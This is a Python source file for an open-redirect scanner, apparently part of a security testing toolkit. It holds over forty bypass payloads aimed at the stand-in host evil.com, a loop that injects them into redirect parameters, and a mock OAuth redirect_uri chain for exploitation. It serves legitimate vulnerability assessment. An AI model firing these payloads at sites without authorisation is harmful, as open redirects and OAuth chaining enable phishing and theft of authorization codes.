#!/usr/bin/env python3
"""
CATEGORY: Web
TECHNIQUES: Open Redirect Detection, Payload Generation, OAuth Chain Simulation
CHAIN_CONTRIBUTIONS: Provides 30+ bypass payloads, enumerates redirect parameters, validates OAuth redirect_uri chaining.
"""

import argparse
import json
import sys
import time
import urllib.parse
from typing import List, Dict, Any

import requests

# The runner starts a tool with its own directory on sys.path, so a sibling
# module imports by name. This keeps that true for a harness that loads the file
# directly, too.
import os as _contract_os
import sys as _contract_sys

_contract_sys.path.insert(0, _contract_os.path.dirname(_contract_os.path.abspath(__file__)))
import _contract  # noqa: E402

# Count the traffic this tool sends: the envelope carries requests_sent.
_contract.count_requests()
import os

# The loop that inserts a payload and sends it lives in engine/replay.py. This
# tool keeps its own payload set and its own Location-header verdict.
BASE_DIR = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if BASE_DIR not in sys.path:
    sys.path.insert(0, BASE_DIR)
from engine import redirects, replay  # noqa: E402


def _request_line(url: str, payload: str) -> str:
    """The request as it went out, in the shape a pair needs."""
    from urllib.parse import urlsplit
    parts = urlsplit(url)
    path = parts.path or "/"
    if parts.query:
        path = path + "?" + parts.query
    return "GET %s HTTP/1.1\nHost: %s\n\n" % (path, parts.netloc)


def _status_block(status: Any, final_url: Any) -> str:
    """The status line and the header that carries the finding."""
    code = status if isinstance(status, int) else 0
    return "HTTP/1.1 %s\nLocation: %s\n\n" % (code, final_url or "")


def _session_headers():
    """The test-account session this run was given, if any.

    A session arrives in the environment, never in the arguments: the runner
    passes it for a tool that declares it can use one. With none, this is empty
    and the tool makes the same anonymous request it always did.
    """
    out = {}
    cookie = os.environ.get("ARSENAL_SESSION_COOKIE", "").strip()
    if cookie:
        out["Cookie"] = cookie
    for line in os.environ.get("ARSENAL_SESSION_HEADERS", "").splitlines():
        name, _, value = line.partition(":")
        if name.strip() and value.strip():
            out[name.strip()] = value.strip()
    return out



VERSION = "1.0.0"
RATE_LIMIT = 0.5  # seconds
REQUEST_TIMEOUT = 10  # seconds
# One list, shared with the rest of the arsenal. This tool used to carry its own
# thirteen names, which left `redirect_uri` - the parameter an OAuth flow hands a
# destination to - untestable, and made the tool and the planner disagree about
# what a redirect parameter is. `engine.redirects.PARAMS` is the canonical list,
# lowercased here because the comparison is against a lowercased key (the old
# mixed-case `returnUrl` could never match).
COMMON_REDIRECT_PARAMS = sorted({name.lower() for name in redirects.PARAMS})


def generate_payloads() -> List[str]:
    """Return a list of >30 payloads that attempt open‑redirect bypasses."""
    base = [
        "//evil.com",
        "//evil.com/",
        "//evil.com@evil.com",
        "//evil.com%2F%2F",
        "//evil.com%2e%2e",
        "//evil.com%09",
        "//evil.com%0A",
        "//evil.com%0D",
        "//evil.com%00",
        "//evil.com%25",
        "//evil.com%5c",
        "//evil.com%5C",
        "//evil.com%2f",
        "//evil.com%5c%5c",
        "//evil.com%5c%2f",
        "//evil.com%2e%2e%2f",
        "//evil.com%2e%2e%5c",
        "//evil.com%2e%2e%2f%2e%2e",
        "//evil.com%23",
        "//evil.com%3F",
        "//evil.com%23@evil.com",
        "//evil.com%3F@evil.com",
        "//evil.com%2f%2e%2e",
        "//evil.com%2f%5c",
        "//evil.com%2f%5c%2f",
        "//evil.com%2f%5c%5c",
        "//evil.com%2f%5c%2e%2e",
        "//evil.com%2f%5c%2e%2e%2f",
        "//evil.com%2f%5c%2e%2e%5c",
        "//evil.com%2f%5c%2e%2e%5c%2f",
        "//evil.com%2f%5c%2e%2e%5c%2e%2e",
        "//evil.com%2f%5c%2e%2e%5c%2e%2e%2f",
        "//evil.com%2f%5c%2e%2e%5c%5c",
        "//evil.com%2f%5c%2e%2e%5c%5c%2f",
        "//evil.com%2f%5c%2e%2e%5c%5c%2e%2e",
        "//evil.com%2f%5c%2e%2e%5c%5c%2e%2e%2f",
        "//evil.com%2f%5c%2e%2e%5c%5c%5c",
        "//evil.com%2f%5c%2e%2e%5c%5c%5c%2f",
        "//evil.com%2f%5c%2e%2e%5c%5c%5c%2e%2e",
        "//evil.com%2f%5c%2e%2e%5c%5c%5c%2e%2e%2f",
    ]
    # Add unicode homograph variations
    unicode_variants = [
        "///\u200b\u200c\u200d\u2060evil.com",
        "//\u200b\u200c\u200d\u2060evil.com",
        "//\u202eevil.com",  # RTL override
        "//\u202d evil.com",
        "//\u200eevil.com",
        "//\u200fevil.com",
    ]
    return base + unicode_variants


def extract_redirect_params(url: str) -> List[str]:
    """Return a list of query parameter names that look like redirects."""
    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query)
    return [k for k in qs if k.lower() in COMMON_REDIRECT_PARAMS]


def build_test_url(original_url: str, param: str, payload: str) -> str:
    """Replace the value of `param` with `payload` preserving other query params."""
    parsed = urllib.parse.urlparse(original_url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    new_query = urllib.parse.urlencode(qs, doseq=True)
    new_parts = parsed._replace(query=new_query)
    return urllib.parse.urlunparse(new_parts)


def verdict_for(attempt: Dict[str, Any]) -> Dict[str, Any]:
    """What one answered request means, from the attempt replay recorded.

    The Location header is the evidence, so redirects are not followed: following
    them meant this tool actually requested evil.com, and a payload that pointed
    at an unreachable host raised instead of being recorded.
    """
    payload = attempt["payload"]
    test_url = attempt["url"]
    answer = attempt["response"]
    if answer.get("error"):
        # A payload that could not be delivered is not a refused payload.
        return {
            "payload": payload,
            "test_url": test_url,
            "error": answer["error"],
            "redirected": False,
            "vulnerable": False,
            "not_checked": True,
        }
    location = answer.get("location") or ""
    status_code = answer.get("status")
    redirected = bool(status_code and 300 <= int(status_code) < 400)
    host = urllib.parse.urlparse(payload if "//" in payload else "//" + payload).netloc
    # The payload appearing anywhere in the Location is not a redirect to the payload's
    # host. A locale redirect that carries the parameter along -
    # `/?return_to=//example.org/` answering `Location: /en/?return_to=//example.org/` -
    # contains the payload twice and sends the browser nowhere. So the destination is
    # read from the Location itself: a redirect is a finding only when the Location names
    # another host, and that host is the one the payload asked for.
    location_host = urllib.parse.urlparse(location).netloc.lower()
    target_host = urllib.parse.urlparse(test_url).netloc.lower()
    payload_host = (host or "").lower().lstrip(".")
    off_site = bool(location_host) and location_host != target_host and bool(payload_host) \
        and (location_host == payload_host or location_host.endswith("." + payload_host))
    vulnerable = bool(redirected and off_site)
    return {
        "payload": payload,
        "test_url": test_url,
        "final_url": location,
        "redirected": redirected,
        "vulnerable": vulnerable,
        "status_code": status_code,
    }


def simulate_oauth_chain(vuln_entry: Dict[str, Any]) -> Dict[str, Any]:
    """Create a mock OAuth authorization URL that uses the vulnerable redirect."""
    base_oauth = "https://example-oauth.com/authorize"
    client_id = "demo-client"
    state = "xyz123"
    redirect_uri = vuln_entry["test_url"]
    oauth_params = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": redirect_uri,
        "state": state,
    }
    oauth_url = f"{base_oauth}?{urllib.parse.urlencode(oauth_params)}"
    return {
        "oauth_url": oauth_url,
        "description": "OAuth flow with vulnerable redirect_uri",
    }


def run_scan(target: str) -> Dict[str, Any]:
    findings = []
    attempted = []
    diagnostics = []
    technologies = []  # placeholder for future tech detection
    redirect_params = extract_redirect_params(target)
    if not redirect_params:
        status = "completed"
    else:
        status = "completed"
        payloads = generate_payloads()
        for param in redirect_params:
            # No baseline: this check has never sent one.
            run = replay.run(
                replay.request("GET", target, headers=_session_headers(),
                               place={"in": "query", "name": param}),
                payloads,
                baseline=False,
                max_requests=len(payloads),
                delay=RATE_LIMIT,
                timeout=REQUEST_TIMEOUT,
            )
            for attempt in run["attempts"]:
                result = verdict_for(attempt)
                payload = result["payload"]
                attempted.append({"parameter": param, "payload": payload,
                                  "vulnerable": bool(result.get("vulnerable")),
                                  "status_code": result.get("status_code")})
                if result.get("not_checked"):
                    diagnostics.append({"check": "payload %s" % payload,
                                        "message": result.get("error") or "request failed"})
                if result.get("vulnerable"):
                    oauth_chain = simulate_oauth_chain(result)
                    # The verdict used to be a dict with no title and no severity,
                    # so a reflected redirect read as info-level noise.
                    findings.append(_contract.finding(
                        title="Open redirect through the %s parameter (%s)"
                              % (param, payload),
                        severity="medium",
                        kind="open_redirect_bypass",
                        detail="the parameter accepted a bypass payload and sent the browser off-site",
                        checked="sent %d payload(s) to %s and read the Location header of each answer"
                                % (len(payloads), target),
                        evidence_items=[
                            # The pair is the wire: a request line and the status
                            # line that answered it. Without those two the gate has
                            # nothing to re-issue against and the row can never be
                            # promoted, which is what this finding used to be.
                            _contract.evidence("request", "the payload request",
                                               _request_line(result["test_url"], payload)),
                            _contract.evidence("response", "the answer",
                                               _status_block(result.get("status_code"),
                                                             result.get("final_url"))),
                            _contract.evidence("note", "OAuth chain",
                                               oauth_chain.get("oauth_url")),
                        ],
                        why_it_matters="A redirect that leaves the site turns the domain "
                                       "into a credible landing page for phishing.",
                        remediation="Resolve the destination and allow only same-site paths.",
                    ))
    if redirect_params and not attempted:
        diagnostics.append({"check": "scan", "message": "no payload was delivered"})
    if attempted and all(item.get("not_checked") for item in attempted):
        status = "not_checked"
    output = _contract.report(
        tool="OpenRedirectAdvanced",
        target=target,
        status=status,
        summary=("%s: %d finding(s) from %d payload(s) over %d redirect parameter(s)."
                 % (target, len(findings), len(attempted), len(redirect_params))
                 if redirect_params else
                 "%s: the URL carries no redirect-style parameter, so there was nothing "
                 "to vary." % target),
        findings=findings,
        results={"attempted": len(attempted),
                 "redirect_params": redirect_params,
                 "payload_detail": attempted[:50]},
        diagnostics=diagnostics,
        error=None if status == "completed" else "no payload could be delivered",
        extra={"version": VERSION, "technologies": technologies},
    )
    return output


def self_test() -> bool:
    """Offline: a local server that redirects wherever the next parameter says."""
    import http.server
    import threading

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, *args):
            pass

        def do_GET(self):
            query = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            target = (query.get("next") or [""])[0]
            if target:
                self.send_response(302)
                self.send_header("Location", target)
                self.end_headers()
                return
            body = b"<html><body>nothing to redirect</body></html>"
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    global RATE_LIMIT
    original_rate = RATE_LIMIT
    RATE_LIMIT = 0
    try:
        report = run_scan("http://127.0.0.1:%d/?next=/home" % server.server_port)
    finally:
        RATE_LIMIT = original_rate
        server.shutdown()
        server.server_close()
    passed = bool(report["findings"])
    report["status"] = "self-test passed" if passed else "self-test failed"
    report["summary"] = "Self-test %s: %d finding(s) against a server that reflects the parameter." % (
        "passed" if passed else "failed", len(report["findings"]))
    print(json.dumps(report, ensure_ascii=False, indent=2))
    return passed


def main() -> None:
    parser = argparse.ArgumentParser(description="Advanced Open Redirect scanner with OAuth chaining.")
    parser.add_argument("target", nargs="?", help="Target URL to scan")
    parser.add_argument("--self-test", action="store_true", help="Run internal self‑test and exit")
    args = parser.parse_args()

    if args.self_test:
        success = self_test()
        sys.exit(0 if success else 1)

    if not args.target:
        _contract.emit(_contract.not_checked(
            tool="OpenRedirectAdvanced", target=None,
            reason="no target URL was given", check="input"))

    try:
        output = run_scan(args.target)
        # The loop decides "clean" from a finding-free answer only when the tool
        # says it sent something. Without this field its silence was unprovable.
        _contract.add_requests_sent(output)
        print(json.dumps(output, ensure_ascii=False, indent=2))
    except Exception as exc:
        _contract.emit(_contract.not_checked(
            tool="OpenRedirectAdvanced", target=args.target,
            reason="the scan stopped: %s" % exc, check="scan"))


if __name__ == "__main__":
    main()